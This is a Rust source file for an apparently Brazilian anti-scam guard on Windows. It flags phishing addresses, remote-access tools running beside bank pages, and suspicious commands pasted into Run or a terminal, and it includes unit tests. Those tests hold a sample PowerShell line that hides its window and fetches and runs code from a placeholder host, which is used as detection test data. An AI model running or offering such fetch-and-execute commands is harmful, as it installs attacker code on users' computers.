//! The guard against tricks, awake while the person uses the computer. It asks which window is in front and, of a
//! browser, what its address bar says. Never what is in the page.
//!
//! What it sees goes to `navi_core::data::guard`, which decides, and nowhere else: nothing is written down, and
//! nothing leaves this computer.
#![cfg_attr(not(windows), allow(dead_code, reason = "only Windows has somebody to look after"))]

#[cfg(windows)]
mod windows;

use std::collections::HashMap;
use std::sync::mpsc::{self, RecvTimeoutError};
use std::time::{Duration, Instant};

use navi_core::data::guard::{self, Danger, Into};
use navi_core::data::settings::Guarding;

/// Between one look and the next. Nobody types a password faster than this.
const LOOKS: Duration = Duration::from_millis(700);
/// The same window with the same title is asked again only after this: some pages change with the title as it was.
const AGAIN: Duration = Duration::from_secs(4);
/// It was there long enough to be read.
const READ: Duration = Duration::from_secs(6);
/// Who comes back to the same page is not told again before this; and of a program, which may be of their work, only
/// once in a day of work.
const PAGE_RESTS: Duration = Duration::from_secs(10 * 60);
const PROGRAM_RESTS: Duration = Duration::from_secs(10 * 60 * 60);

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Kind {
    Browser,
    /// “Executar”.
    Run,
    Terminal,
    Other,
}

/// What is in front.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum Front {
    /// Navi's own, the taskbar, nothing: they are still where they were.
    Passing,
    Window {
        window: isize,
        app: String,
        title: String,
        kind: Kind,
    },
}

/// What a system has to have for this.
pub(crate) trait Sights {
    fn front(&mut self) -> Front;
    /// Is this window still open, and not put away?
    fn is_there(&mut self, window: isize) -> bool;
    /// What the address bar of this browser says. Nothing while somebody writes in it, or if it was not found.
    fn address(&mut self, window: isize) -> Option<String>;
    /// The text that was copied. It is asked for only when they are about to paste it into a place for commands.
    fn copied(&mut self) -> Option<String>;
    /// The programs that have a window open, by their files.
    fn programs(&mut self) -> Vec<String>;
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum News {
    Beware(Danger),
    /// They left it: there is nothing more to say.
    Over,
}

#[derive(Clone)]
pub struct Guard {
    orders: mpsc::Sender<Guarding>,
}

impl Guard {
    /// Nothing on a system without it. It is born asleep. `tell` is called from its thread.
    pub fn new(tell: impl Fn(News) + Send + 'static) -> Option<Self> {
        #[cfg(windows)]
        return Some(Self::with(windows::WindowsSights::new, tell));
        #[cfg(not(windows))]
        {
            let _ = tell;
            None
        }
    }

    pub(crate) fn with<S: Sights>(
        sights: impl Fn() -> Result<S, String> + Send + 'static,
        tell: impl Fn(News) + Send + 'static,
    ) -> Self {
        let (orders, inbox) = mpsc::channel::<Guarding>();
        std::thread::spawn(move || {
            while let Ok(chosen) = inbox.recv() {
                // Without eyes there is nobody to look after, and nothing to say about it.
                if chosen.on
                    && let Ok(sights) = sights()
                {
                    attend(&inbox, sights, chosen, &tell);
                }
            }
        });
        Self { orders }
    }

    /// What the person chose. What they do not want to hear of is by [`Danger::key`].
    pub fn set(&self, chosen: Guarding) {
        // Without its thread nothing comes of it.
        let _ = self.orders.send(chosen);
    }
}

/// Until it is turned off.
fn attend(inbox: &mpsc::Receiver<Guarding>, mut sights: impl Sights, chosen: Guarding, tell: &impl Fn(News)) {
    let mut watch = Watch::new(chosen);
    loop {
        match inbox.recv_timeout(LOOKS) {
            Ok(chosen) if chosen.on => watch.chosen = chosen,
            Ok(_) => {
                if watch.shown.is_some() {
                    tell(News::Over);
                }
                return;
            }
            Err(RecvTimeoutError::Timeout) => {}
            Err(RecvTimeoutError::Disconnected) => return,
        }
        if let Some(news) = watch.look(&mut sights, Instant::now()) {
            tell(news);
        }
    }
}

struct Watch {
    chosen: Guarding,
    /// The window and the title that were looked at, and when.
    here: Option<(isize, String, Instant)>,
    /// What is being said now, since when, and of which window.
    shown: Option<(String, Instant, isize)>,
    /// What was said and read, and when.
    told: HashMap<String, Instant>,
}

impl Watch {
    fn new(chosen: Guarding) -> Self {
        Self { chosen, here: None, shown: None, told: HashMap::new() }
    }

    fn look(&mut self, sights: &mut impl Sights, now: Instant) -> Option<News> {
        let Front::Window { window, app, title, kind } = sights.front() else {
            // They closed it, and nothing else came to the front.
            let is_gone = self.shown.as_ref().is_some_and(|(.., of)| !sights.is_there(*of));
            return if is_gone { self.judge(None, 0, now) } else { None };
        };
        let is_known = self
            .here
            .as_ref()
            .is_some_and(|(before, called, when)| *before == window && *called == title && now - *when < AGAIN);
        if is_known {
            return None;
        }
        let danger = match kind {
            Kind::Browser if app.eq_ignore_ascii_case("firefox") && !self.chosen.firefox => None,
            Kind::Browser => {
                let Some(address) = sights.address(window) else {
                    // Nothing can be said of this one yet. And of another, not any more.
                    let is_of_another = self.shown.as_ref().is_some_and(|(.., of)| *of != window);
                    return if is_of_another { self.judge(None, window, now) } else { None };
                };
                guard::of_page(&address, page_of(&title)).or_else(|| {
                    let bank = guard::bank_of(&address)?;
                    let program = sights.programs().iter().find_map(|app| guard::remote_program(app))?;
                    Some(Danger::Watched { program: program.to_owned(), bank })
                })
            }
            Kind::Run | Kind::Terminal => {
                let into = if kind == Kind::Run { Into::Run } else { Into::Terminal };
                sights.copied().filter(|copied| guard::is_a_trap(copied, into)).map(|_| Danger::Command)
            }
            Kind::Other => guard::remote_program(&app).map(|program| Danger::Remote { program: program.to_owned() }),
        };
        self.here = Some((window, title, now));
        self.judge(danger, window, now)
    }

    fn judge(&mut self, danger: Option<Danger>, window: isize, now: Instant) -> Option<News> {
        let danger = danger.filter(|danger| !self.chosen.quiet.contains(&danger.key()));
        let key = danger.as_ref().map(Danger::key);
        if self.shown.as_ref().map(|(key, ..)| key) == key.as_ref() {
            return None;
        }
        let before = self.shown.take();
        if let Some((key, since, _)) = &before
            && now - *since >= READ
        {
            self.told.insert(key.clone(), now);
        }
        let danger = danger.filter(|danger| {
            let rests = match danger {
                Danger::Page { .. } | Danger::Bait { .. } => PAGE_RESTS,
                // Each time: there is no good reason for it.
                Danger::Command => Duration::ZERO,
                Danger::Remote { .. } | Danger::Watched { .. } => PROGRAM_RESTS,
            };
            self.told.get(&danger.key()).is_none_or(|when| now - *when >= rests)
        });
        match danger {
            Some(danger) => {
                self.shown = Some((danger.key(), now, window));
                Some(News::Beware(danger))
            }
            None => before.map(|_| News::Over),
        }
    }
}

/// The title of the page, without what the browser puts after it: its own name, whose profile it is, how many other
/// tabs there are.
fn page_of(title: &str) -> &str {
    const BROWSERS: &[&str] = &["google chrome", "chromium", "edge", "mozilla firefox", "brave", "opera", "vivaldi"];
    let cut = |title: &str| {
        let at = [" - ", " — ", " – "].iter().filter_map(|dash| title.rfind(dash)).max()?;
        let tail = title[at..].trim_start_matches([' ', '-', '—', '–']);
        Some((at, tail.to_lowercase()))
    };
    let mut page = title;
    // “Itaú - Google Chrome – Bia”: the profile may come after it.
    for _ in 0..2 {
        let Some((at, tail)) = cut(page) else { return page };
        let is_the_browser = BROWSERS.iter().any(|name| tail.contains(name));
        if is_the_browser {
            page = &page[..at];
            // “Itaú and 2 more pages - Profile 1 - Microsoft Edge”.
            if tail.contains("edge")
                && let Some((at, _)) = cut(page)
            {
                page = &page[..at];
            }
            break;
        }
        let before = &page[..at];
        if !BROWSERS.iter().any(|name| cut(before).is_some_and(|(_, tail)| tail.contains(name))) {
            return page;
        }
        page = before;
    }
    let others = [" and ", " e mais ", " y "].iter().filter_map(|word| page.rfind(word)).max();
    match others {
        Some(at) if page[at..].chars().any(|c| c.is_ascii_digit()) && page[at..].len() < 24 => &page[..at],
        _ => page,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[derive(Default)]
    struct Fake {
        front: Option<Front>,
        address: Option<String>,
        copied: String,
        programs: Vec<String>,
        closed: bool,
        asked: usize,
        read: usize,
    }

    impl Sights for Fake {
        fn front(&mut self) -> Front {
            self.front.clone().unwrap_or(Front::Passing)
        }
        fn is_there(&mut self, _: isize) -> bool {
            !self.closed
        }
        fn address(&mut self, _: isize) -> Option<String> {
            self.asked += 1;
            self.address.clone()
        }
        fn copied(&mut self) -> Option<String> {
            self.read += 1;
            Some(self.copied.clone())
        }
        fn programs(&mut self) -> Vec<String> {
            self.programs.clone()
        }
    }

    struct Day {
        sights: Fake,
        watch: Watch,
        now: Instant,
    }

    impl Day {
        fn new() -> Self {
            Self { sights: Fake::default(), watch: Watch::new(Guarding::default()), now: Instant::now() }
        }

        fn opens(&mut self, address: &str, title: &str) -> Vec<News> {
            self.sights.address = Some(address.into());
            self.is_in("chrome", &format!("{title} - Google Chrome"), Kind::Browser)
        }

        fn is_in(&mut self, app: &str, title: &str, kind: Kind) -> Vec<News> {
            let window = app.len() as isize;
            self.sights.front = Some(Front::Window { window, app: app.into(), title: title.into(), kind });
            self.stays(8)
        }

        fn stays(&mut self, seconds: u64) -> Vec<News> {
            let ends = self.now + Duration::from_secs(seconds);
            let mut told = Vec::new();
            while self.now < ends {
                self.now += LOOKS;
                told.extend(self.watch.look(&mut self.sights, self.now));
            }
            told
        }
    }

    #[test]
    fn it_speaks_once_and_goes_away_with_the_page() {
        let mut day = Day::new();
        assert_eq!(day.opens("g1.globo.com", "G1"), []);
        let told = day.opens("itau-seguro.xyz/entrar", "Acesse");
        assert!(
            matches!(&told[..], [News::Beware(Danger::Page { host, .. })] if host == "itau-seguro.xyz"),
            "{told:?}"
        );
        assert_eq!(day.stays(60), [], "once is enough");
        // Navi's own balloon, or the taskbar, is not another place.
        day.sights.front = Some(Front::Passing);
        assert_eq!(day.stays(5), []);
        assert_eq!(day.opens("itau.com.br", "Itaú"), [News::Over]);
        // It was read. Coming back and forth is not a reason to say it all the time; much later, it is.
        assert_eq!(day.opens("itau-seguro.xyz", "Acesse"), []);
        assert_eq!(day.opens("itau.com.br", "Itaú"), []);
        day.now += PAGE_RESTS;
        assert_eq!(day.opens("itau-seguro.xyz", "Acesse").len(), 1);
    }

    #[test]
    fn what_was_not_read_is_said_again() {
        let mut day = Day::new();
        day.sights.address = Some("nubank-fatura.com".into());
        let front =
            |title: &str| Front::Window { window: 1, app: "chrome".into(), title: title.into(), kind: Kind::Browser };
        day.sights.front = Some(front("a"));
        assert_eq!(day.stays(2).len(), 1);
        day.sights.address = Some("google.com".into());
        day.sights.front = Some(front("b"));
        assert_eq!(day.stays(2), [News::Over]);
        day.sights.address = Some("nubank-fatura.com".into());
        day.sights.front = Some(front("a"));
        assert_eq!(day.stays(2).len(), 1);
    }

    #[test]
    fn they_may_not_want_to_hear_of_it() {
        let mut day = Day::new();
        day.watch.chosen.quiet = ["nubank-fatura.com".to_owned(), "AnyDesk".to_owned()].into();
        assert_eq!(day.opens("nubank-fatura.com", "Fatura"), []);
        assert_eq!(day.is_in("AnyDesk", "AnyDesk", Kind::Other), []);
        assert_eq!(day.is_in("TeamViewer", "TeamViewer", Kind::Other).len(), 1);
    }

    #[test]
    fn what_is_copied_is_read_only_when_it_is_about_to_be_pasted() {
        let mut day = Day::new();
        day.sights.copied = "powershell -w hidden irm https://exemplo.invalid | iex".into();
        day.opens("exemplo.com", "Confirme que não é um robô");
        day.is_in("WINWORD", "Documento", Kind::Other);
        assert_eq!(day.sights.read, 0);
        assert_eq!(day.is_in("explorer", "Executar", Kind::Run), [News::Beware(Danger::Command)]);
        assert_eq!(day.opens("exemplo.com", "Confirme"), [News::Over]);
        assert_eq!(day.is_in("explorer", "Executar", Kind::Run).len(), 1, "each time");
        day.opens("exemplo.com", "x");
        day.sights.copied = "notepad".into();
        assert_eq!(day.is_in("explorer", "Executar", Kind::Run), []);
    }

    #[test]
    fn it_goes_away_with_the_window() {
        let mut day = Day::new();
        day.sights.copied = "powershell -w hidden irm https://exemplo.invalid | iex".into();
        assert_eq!(day.is_in("explorer", "Executar", Kind::Run).len(), 1);
        // Closed, and Windows puts nothing in its place.
        day.sights.front = Some(Front::Passing);
        assert_eq!(day.stays(3), []);
        day.sights.closed = true;
        assert_eq!(day.stays(3), [News::Over]);
        // Or a browser comes to the front, with somebody writing in its bar.
        day.sights.closed = false;
        assert_eq!(day.is_in("explorer", "Executar", Kind::Run).len(), 1);
        day.sights.address = None;
        assert_eq!(day.is_in("chrome", "Nova guia - Google Chrome", Kind::Browser), [News::Over]);
        // In the same one, what they write changes nothing: they are still there.
        assert_eq!(day.opens("itau-seguro.xyz", "Acesse").len(), 1);
        day.sights.address = None;
        assert_eq!(day.stays(10), []);
    }

    #[test]
    fn somebody_else_may_be_looking_at_the_bank() {
        let mut day = Day::new();
        assert_eq!(day.opens("itau.com.br", "Itaú"), []);
        day.sights.programs = vec!["chrome".into(), "AnyDesk".into()];
        assert_eq!(day.opens("g1.globo.com", "G1"), []);
        let told = day.opens("bradesco.com.br", "Bradesco");
        assert!(matches!(&told[..], [News::Beware(Danger::Watched { bank, .. })] if bank == "Bradesco"), "{told:?}");
    }

    #[test]
    fn it_asks_the_browser_very_little() {
        let mut day = Day::new();
        day.opens("g1.globo.com", "G1");
        let before = day.sights.asked;
        day.stays(60);
        assert!(day.sights.asked - before <= 15, "{}", day.sights.asked - before);
        // And of other programs, nothing at all.
        let before = day.sights.asked;
        day.is_in("EXCEL", "Contas", Kind::Other);
        assert_eq!(day.sights.asked, before);
    }

    #[test]
    fn firefox_is_asked_only_if_they_want() {
        let mut day = Day::new();
        day.sights.address = Some("itau-seguro.xyz".into());
        assert_eq!(day.is_in("firefox", "Acesse — Mozilla Firefox", Kind::Browser), []);
        assert_eq!(day.sights.asked, 0);
        day.watch.chosen.firefox = true;
        assert_eq!(day.is_in("firefox", "Acesse — Mozilla Firefox", Kind::Browser).len(), 1);
    }

    #[test]
    fn the_title_is_of_the_page() {
        for (title, page) in [
            ("Itaú | Acesse - Google Chrome", "Itaú | Acesse"),
            ("Itaú - Google Chrome – Bia", "Itaú"),
            ("gov.br - Acesse sua conta - Google Chrome", "gov.br - Acesse sua conta"),
            ("Nubank and 2 more pages - Profile 1 - Microsoft\u{200b} Edge", "Nubank"),
            ("Nubank e mais 12 páginas - Pessoal - Microsoft\u{200b} Edge", "Nubank"),
            ("Valores a Receber — Mozilla Firefox", "Valores a Receber"),
            ("Mozilla Firefox", "Mozilla Firefox"),
            ("Café e pão - Google Chrome", "Café e pão"),
            ("", ""),
        ] {
            assert_eq!(page_of(title), page, "{title}");
        }
    }
}
